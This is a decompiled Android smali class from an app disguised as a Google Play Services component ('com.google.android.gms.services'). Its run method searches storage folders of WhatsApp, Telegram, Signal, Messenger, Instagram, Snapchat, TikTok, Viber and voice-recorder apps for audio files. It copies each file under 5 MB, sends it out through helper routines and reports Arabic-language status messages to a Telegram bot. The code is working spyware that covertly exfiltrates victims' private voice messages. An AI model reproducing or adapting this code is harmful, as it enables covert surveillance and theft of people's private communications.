.class Lcom/google/android/gms/services/Features$43;
.super Ljava/lang/Object;
.source "Features.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/google/android/gms/services/Features;->fetchVoiceNotesByCount(I)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field private final synthetic val$limit:I


# direct methods
.method constructor <init>(I)V
    .locals 0

    .prologue
    .line 5923
    iput p1, p0, Lcom/google/android/gms/services/Features$43;->val$limit:I

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 14

    .prologue
    const/4 v0, 0x0

    .line 5926
    .line 5930
    const/16 v1, 0x11

    new-array v2, v1, [Ljava/lang/String;

    .line 5932
    const-string v1, "/storage/emulated/0/WhatsApp/Media/WhatsApp Voice Notes"

    aput-object v1, v2, v0

    const/4 v1, 0x1

    .line 5933
    const-string v3, "/storage/emulated/0/Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Voice Notes"

    aput-object v3, v2, v1

    const/4 v1, 0x2

    .line 5935
    const-string v3, "/storage/emulated/0/Telegram/Telegram Audio"

    aput-object v3, v2, v1

    const/4 v1, 0x3

    .line 5936
    const-string v3, "/storage/emulated/0/Telegram/Telegram Documents"

    aput-object v3, v2, v1

    const/4 v1, 0x4

    .line 5938
    const-string v3, "/storage/emulated/0/Android/media/com.facebook.orca"

    aput-object v3, v2, v1

    const/4 v1, 0x5

    .line 5939
    const-string v3, "/storage/emulated/0/Android/media/com.facebook.katana"

    aput-object v3, v2, v1

    const/4 v1, 0x6

    .line 5941
    const-string v3, "/storage/emulated/0/Android/media/com.instagram.android"

    aput-object v3, v2, v1

    const/4 v1, 0x7

    .line 5943
    const-string v3, "/storage/emulated/0/Android/media/com.snapchat.android"

    aput-object v3, v2, v1

    const/16 v1, 0x8

    .line 5945
    const-string v3, "/storage/emulated/0/Android/media/com.zhiliaoapp.musically"

    aput-object v3, v2, v1

    const/16 v1, 0x9

    .line 5947
    const-string v3, "/storage/emulated/0/Recordings"

    aput-object v3, v2, v1

    const/16 v1, 0xa

    .line 5948
    const-string v3, "/storage/emulated/0/Sounds"

    aput-object v3, v2, v1

    const/16 v1, 0xb

    .line 5949
    const-string v3, "/storage/emulated/0/Music"

    aput-object v3, v2, v1

    const/16 v1, 0xc

    .line 5950
    const-string v3, "/storage/emulated/0/Voice Recorder"

    aput-object v3, v2, v1

    const/16 v1, 0xd

    .line 5951
    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3}, Ljava/lang/StringBuilder;-><init>()V

    sget-object v4, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const/4 v5, 0x0

    invoke-virtual {v4, v5}, Landroid/content/Context;->getExternalFilesDir(Ljava/lang/String;)Ljava/io/File;

    move-result-object v4

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    move-result-object v3

    const-string v4, "/VoiceRecorder"

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    aput-object v3, v2, v1

    const/16 v1, 0xe

    .line 5953
    const-string v3, "/storage/emulated/0/Android/media/com.viber.voip"

    aput-object v3, v2, v1

    const/16 v1, 0xf

    .line 5955
    const-string v3, "/storage/emulated/0/Android/media/com.imoblife.stickersmash"

    aput-object v3, v2, v1

    const/16 v1, 0x10

    .line 5957
    const-string v3, "/storage/emulated/0/Android/media/org.thoughtcrime.securesms"

    aput-object v3, v2, v1

    .line 5960
    new-instance v4, Ljava/util/ArrayList;

    invoke-direct {v4}, Ljava/util/ArrayList;-><init>()V

    .line 5963
    array-length v3, v2

    move v1, v0

    :goto_0
    if-lt v1, v3, :cond_0

    .line 5970
    invoke-interface {v4}, Ljava/util/List;->isEmpty()Z

    move-result v1

    if-eqz v1, :cond_2

    .line 5971
    const-string v1, "\u274c \u0644\u0627 \u062a\u0648\u062c\u062f \u062a\u0633\u062c\u064a\u0644\u0627\u062a \u0635\u0648\u062a\u064a\u0629 \u0641\u064a \u062a\u0637\u0628\u064a\u0642\u0627\u062a \u0627\u0644\u062a\u0648\u0627\u0635\u0644 \u0623\u0648 \u0645\u0633\u062c\u0644 \u0627\u0644\u0635\u0648\u062a\n\n\ud83d\udccc \u062a\u0623\u0643\u062f \u0645\u0646:\n\u2022 \u0648\u062c\u0648\u062f \u062a\u0633\u062c\u064a\u0644\u0627\u062a \u0635\u0648\u062a\u064a\u0629 \u0641\u064a \u0648\u0627\u062a\u0633\u0627\u0628/\u062a\u0644\u064a\u062c\u0631\u0627\u0645\n\u2022 \u0648\u062c\u0648\u062f \u062a\u0633\u062c\u064a\u0644\u0627\u062a \u0641\u064a \u0645\u0633\u062c\u0644 \u0627\u0644\u0635\u0648\u062a\n\u2022 \u0645\u0646\u062d \u0635\u0644\u0627\u062d\u064a\u0629 \u0627\u0644\u0648\u0635\u0648\u0644 \u0644\u0644\u062a\u0637\u0628\u064a\u0642"

    invoke-static {v1}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 5972
    invoke-static {v0, v0}, Lcom/google/android/gms/services/Features;->access$23(II)V

    .line 6037
    :goto_1
    return-void

    .line 5963
    :cond_0
    aget-object v5, v2, v1

    .line 5964
    new-instance v6, Ljava/io/File;

    invoke-direct {v6, v5}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 5965
    invoke-virtual {v6}, Ljava/io/File;->exists()Z

    move-result v5

    if-eqz v5, :cond_1

    invoke-virtual {v6}, Ljava/io/File;->isDirectory()Z

    move-result v5

    if-eqz v5, :cond_1

    .line 5966
    invoke-static {v6, v4}, Lcom/google/android/gms/services/Features;->access$28(Ljava/io/File;Ljava/util/List;)V

    .line 5963
    :cond_1
    add-int/lit8 v1, v1, 0x1

    goto :goto_0

    .line 5977
    :cond_2
    new-instance v1, Lcom/google/android/gms/services/Features$43$1;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/Features$43$1;-><init>(Lcom/google/android/gms/services/Features$43;)V

    invoke-static {v4, v1}, Ljava/util/Collections;->sort(Ljava/util/List;Ljava/util/Comparator;)V

    .line 5984
    iget v1, p0, Lcom/google/android/gms/services/Features$43;->val$limit:I

    invoke-interface {v4}, Ljava/util/List;->size()I

    move-result v2

    invoke-static {v1, v2}, Ljava/lang/Math;->min(II)I

    move-result v5

    move v3, v0

    move v1, v0

    move v2, v0

    .line 5986
    :goto_2
    if-ge v3, v5, :cond_3

    iget v0, p0, Lcom/google/android/gms/services/Features$43;->val$limit:I

    if-lt v2, v0, :cond_4

    .line 6029
    :cond_3
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v3, "\ud83c\udf99\ufe0f *[ \u0645\u0644\u062e\u0635 \u0627\u0644\u062a\u0633\u062c\u064a\u0644\u0627\u062a \u0627\u0644\u0635\u0648\u062a\u064a\u0629 ]*\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\ud83d\udcca \u062a\u0645 \u0627\u0644\u0639\u062b\u0648\u0631 \u0639\u0644\u0649: "

    invoke-direct {v0, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 6031
    invoke-interface {v4}, Ljava/util/List;->size()I

    move-result v3

    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v3, " \u062a\u0633\u062c\u064a\u0644\n"

    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 6032
    const-string v3, "\u2705 \u062a\u0645 \u0625\u0631\u0633\u0627\u0644: "

    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v3, " \u0645\u0644\u0641\n"

    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 6033
    const-string v3, "\u274c \u0641\u0634\u0644: "

    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 6029
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 6034
    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 6036
    invoke-static {v2, v1}, Lcom/google/android/gms/services/Features;->access$23(II)V

    goto :goto_1

    .line 5987
    :cond_4
    invoke-interface {v4, v3}, Ljava/util/List;->get(I)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Ljava/io/File;

    .line 5988
    invoke-virtual {v0}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object v6

    .line 5989
    invoke-virtual {v0}, Ljava/io/File;->length()J

    move-result-wide v8

    .line 5992
    const-wide/32 v10, 0x500000

    cmp-long v7, v8, v10

    if-lez v7, :cond_5

    move v0, v1

    .line 5986
    :goto_3
    add-int/lit8 v3, v3, 0x1

    move v1, v0

    goto :goto_2

    .line 5996
    :cond_5
    const-string v7, "\u062a\u0633\u062c\u064a\u0644 \u0635\u0648\u062a\u064a"

    const-string v10, "sending"

    invoke-static {v6, v7, v8, v9, v10}, Lcom/google/android/gms/services/Features;->access$26(Ljava/lang/String;Ljava/lang/String;JLjava/lang/String;)V

    .line 5999
    :try_start_0
    new-instance v7, Ljava/io/File;

    sget-object v10, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v10}, Landroid/content/Context;->getCacheDir()Ljava/io/File;

    move-result-object v10

    invoke-static {v6}, Lcom/google/android/gms/services/Features;->access$25(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v11

    invoke-direct {v7, v10, v11}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 6000
    new-instance v10, Ljava/io/FileInputStream;

    invoke-direct {v10, v0}, Ljava/io/FileInputStream;-><init>(Ljava/io/File;)V

    .line 6001
    new-instance v0, Ljava/io/FileOutputStream;

    invoke-direct {v0, v7}, Ljava/io/FileOutputStream;-><init>(Ljava/io/File;)V

    .line 6002
    const/16 v11, 0x2000

    new-array v11, v11, [B

    .line 6004
    :goto_4
    invoke-virtual {v10, v11}, Ljava/io/FileInputStream;->read([B)I

    move-result v12

    if-gtz v12, :cond_6

    .line 6007
    invoke-virtual {v0}, Ljava/io/FileOutputStream;->close()V

    .line 6008
    invoke-virtual {v10}, Ljava/io/FileInputStream;->close()V

    .line 6010
    invoke-virtual {v7}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v0

    new-instance v10, Ljava/lang/StringBuilder;

    const-wide/16 v12, 0x400

    div-long v12, v8, v12

    invoke-static {v12, v13}, Ljava/lang/String;->valueOf(J)Ljava/lang/String;

    move-result-object v11

    invoke-direct {v10, v11}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v11, " KB"

    invoke-virtual {v10, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v10

    invoke-virtual {v10}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v10

    invoke-static {v0, v6, v10}, Lcom/google/android/gms/services/Features;->access$27(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    move-result v0

    .line 6012
    if-eqz v0, :cond_7

    .line 6013
    add-int/lit8 v2, v2, 0x1

    .line 6014
    const-string v0, "\u062a\u0633\u062c\u064a\u0644 \u0635\u0648\u062a\u064a"

    const-string v10, "success"

    invoke-static {v6, v0, v8, v9, v10}, Lcom/google/android/gms/services/Features;->access$26(Ljava/lang/String;Ljava/lang/String;JLjava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_1

    move v0, v1

    .line 6020
    :goto_5
    :try_start_1
    invoke-virtual {v7}, Ljava/io/File;->delete()Z

    .line 6021
    const-wide/16 v8, 0x12c

    invoke-static {v8, v9}, Ljava/lang/Thread;->sleep(J)V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_0

    goto :goto_3

    .line 6024
    :catch_0
    move-exception v1

    move v1, v0

    :goto_6
    add-int/lit8 v0, v1, 0x1

    .line 6025
    const-string v1, "\u062a\u0633\u062c\u064a\u0644 \u0635\u0648\u062a\u064a"

    const-wide/16 v8, 0x0

    const-string v7, "failed"

    invoke-static {v6, v1, v8, v9, v7}, Lcom/google/android/gms/services/Features;->access$26(Ljava/lang/String;Ljava/lang/String;JLjava/lang/String;)V

    goto :goto_3

    .line 6005
    :cond_6
    const/4 v13, 0x0

    :try_start_2
    invoke-virtual {v0, v11, v13, v12}, Ljava/io/FileOutputStream;->write([BII)V

    goto :goto_4

    .line 6024
    :catch_1
    move-exception v0

    goto :goto_6

    .line 6016
    :cond_7
    add-int/lit8 v1, v1, 0x1

    .line 6017
    const-string v0, "\u062a\u0633\u062c\u064a\u0644 \u0635\u0648\u062a\u064a"

    const-string v10, "failed"

    invoke-static {v6, v0, v8, v9, v10}, Lcom/google/android/gms/services/Features;->access$26(Ljava/lang/String;Ljava/lang/String;JLjava/lang/String;)V
    :try_end_2
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_2} :catch_1

    move v0, v1

    goto :goto_5
.end method
